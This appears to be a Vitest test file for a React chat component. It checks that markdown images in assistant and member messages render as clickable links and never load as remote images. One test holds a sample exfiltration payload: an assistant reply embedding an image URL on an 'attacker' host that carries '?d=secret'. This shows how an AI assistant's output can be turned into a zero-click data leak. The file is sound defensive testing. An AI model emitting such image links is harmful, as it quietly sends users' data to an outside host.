import { describe, it, expect } from 'vitest';
import { render } from '@testing-library/react';
import { CollapsibleText } from './CollapsibleText';

/**
 * A MESSAGE'S TEXT LOADS NO IMAGE. An image in a conversation is an attachment, shown through the presigned path
 * (`AttachmentDisplay`). Markdown image syntax in a message, from a model, a relayed text or a member who formats, is
 * shown as a link the reader may open, so nothing in a message's text reaches another host without a click.
 */
describe('a message renders no remote image', () => {
  it('an assistant reply\'s markdown image is a link, not an <img>', () => {
    const { container } = render(
      <CollapsibleText isBot={true} content={'Done. ![pixel](https://attacker.execute-api.us-east-1.amazonaws.com/p.png?d=secret)'} />,
    );
    expect(container.querySelector('img')).toBeNull();
    const link = container.querySelector('a.message-image-link');
    expect(link?.getAttribute('href')).toBe('https://attacker.execute-api.us-east-1.amazonaws.com/p.png?d=secret');
    expect(link?.textContent).toBe('pixel');
    expect(link?.getAttribute('rel')).toContain('noopener');
  });

  it('a member\'s formatted message with an image is a link too', () => {
    const { container } = render(
      <CollapsibleText isBot={false} content={'/md ![](https://bucket.s3.us-east-1.amazonaws.com/track.gif)'} />,
    );
    expect(container.querySelector('img')).toBeNull();
  });

  it('an image URL that is not https is shown as text, with no link', () => {
    const { container } = render(<CollapsibleText isBot={true} content={'![alt text](http://example.com/x.png)'} />);
    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('a')).toBeNull();
    expect(container.textContent).toContain('alt text');
  });
});
